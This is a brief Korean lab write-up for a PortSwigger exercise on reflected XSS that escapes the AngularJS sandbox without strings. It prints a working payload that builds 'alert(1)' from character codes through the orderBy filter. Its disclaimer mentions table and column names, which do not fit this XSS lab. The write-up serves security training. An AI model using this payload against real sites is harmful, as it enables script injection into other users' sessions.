# 문자열 없이 AngularJS 샌드박스를 탈출하는 Reflected XSS

- 원문: [Lab](https://portswigger.net/web-security/cross-site-scripting/contexts/client-side-template-injection/lab-angular-sandbox-escape-without-strings)
- 난이도: 🔴 고급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

AngularJS(문자열 사용 차단) 샌드박스 탈출.

## 풀이

문자열 없이 생성자 체인을 타는 알려진 페이로드를 쓴다(버전 의존).

```
toString().constructor.prototype.charAt=[].join; [1]|orderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)=1
```

## 포인트

- 고급 랩. 정확한 페이로드는 AngularJS 버전과 치트시트를 참고해 맞춰야 한다.
